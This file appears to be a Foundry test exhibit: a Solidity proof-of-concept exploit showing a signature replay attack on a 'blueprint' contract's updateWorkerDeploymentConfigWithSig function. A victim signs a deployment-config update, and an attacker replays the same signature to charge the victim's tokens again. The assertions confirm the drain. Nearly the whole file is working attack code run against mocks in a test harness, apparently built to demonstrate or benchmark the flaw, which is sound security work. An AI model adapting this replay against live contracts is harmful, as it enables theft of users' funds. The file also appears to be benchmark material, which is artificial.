// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_11_L11_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xB0B;
    uint256 private constant ATTACKER_PK = 0xBAD;
    uint256 private constant COST = 100e18;
    string private constant CONFIG = "updatedConfig";
    string private constant SERVER = "app.crestal.network";

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address attacker = vm.addr(ATTACKER_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        bytes32 reqId = _createAgent(victim);
        _fundAndApprove(victim);

        bytes memory sig = _signUpdate(VICTIM_PK, projectId, CONFIG);

        _updateWithSig(victim, projectId, reqId, CONFIG, sig);
        uint256 beforeReplay = mockToken.balanceOf(victim);

        _updateWithSig(attacker, projectId, reqId, CONFIG, sig);
        uint256 afterReplay = mockToken.balanceOf(victim);
        assertEq(beforeReplay - afterReplay, COST, "replay did not charge victim");

        vm.prank(victim);
        mockToken.approve(address(blueprint), 0);

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(mockToken), projectId, reqId, CONFIG, sig
            )
        );
        assertFalse(ok, "replay succeeded after revoke");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _createAgent(address victim) private returns (bytes32 reqId) {
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            workerAddress,
            "serverURL",
            address(mockToken)
        );
    }

    function _fundAndApprove(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _signUpdate(uint256 pk, bytes32 pid, string memory config) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, config, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _updateWithSig(
        address caller,
        bytes32 pid,
        bytes32 reqId,
        string memory config,
        bytes memory sig
    ) private {
        vm.prank(caller);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, config, sig);
    }
}
